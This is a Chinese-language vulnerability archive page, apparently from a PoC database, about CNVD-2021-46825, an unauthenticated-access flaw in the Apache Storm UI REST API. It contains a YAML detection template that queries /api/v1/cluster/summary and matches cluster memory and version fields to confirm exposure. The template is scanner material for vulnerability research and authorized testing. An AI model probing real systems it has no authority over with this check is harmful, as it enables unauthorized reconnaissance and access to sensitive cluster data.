---
title: 'CNVD-2021-46825: Apache storm未经授权的访问'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache storm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-46825.yaml
biupoc_url: https://poc.biu.life/ti/Fo0YycFhGW-tU7S5DTOiM-6a7AZHuJTwT8p8zw57AFO_Az_KXaFHMFTWnX1ZhW_yInuWfcRoq1oAZ-7TUfB8RlneXoljCwtUR9Efkzo
references:
- https://avd.aliyun.com/detail?id=AVD-2021-889717
- https://www.ddpoc.com/DVB-2021-3021.html
- https://zone.ci/e/tags/index.php?page=2222&tagname=%E5%88%A9%E7%94%A8%E6%83%85%E5%86%B5&line=25&tempid=11
---

# CNVD-2021-46825: Apache storm未经授权的访问

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Fo0YycFhGW-tU7S5DTOiM-6a7AZHuJTwT8p8zw57AFO_Az_KXaFHMFTWnX1ZhW_yInuWfcRoq1oAZ-7TUfB8RlneXoljCwtUR9Efkzo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache storm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache storm存在未经授权的访问漏洞，攻击者可利用该漏洞未授权访问，从而获取敏感信息及进行未授权操作等。

## PoC

```yaml
id: CNVD-2021-46825

info:
  name: Apache storm未经授权的访问
  author: wulalalaaa
  severity: critical
  description: |-
    Apache storm存在未经授权的访问漏洞，攻击者可利用该漏洞未授权访问，从而获取敏感信息及进行未授权操作等。
  reference:
    - https://storm.apache.org/releases/current/STORM-UI-REST-API.html
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: cnvd,cnvd2021,unauth,storm
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /api/v1/cluster/summary
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(b"{\"totalMem\":") && response.body.bcontains(b"\"stormVersion\":")
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-46825-apache-storm未经授权的访问.yaml`](../../pocs/2025/2025_cnvd-2021-46825-apache-storm未经授权的访问.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-46825.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-889717
- https://www.ddpoc.com/DVB-2021-3021.html
- https://zone.ci/e/tags/index.php?page=2222&tagname=%E5%88%A9%E7%94%A8%E6%83%85%E5%86%B5&line=25&tempid=11
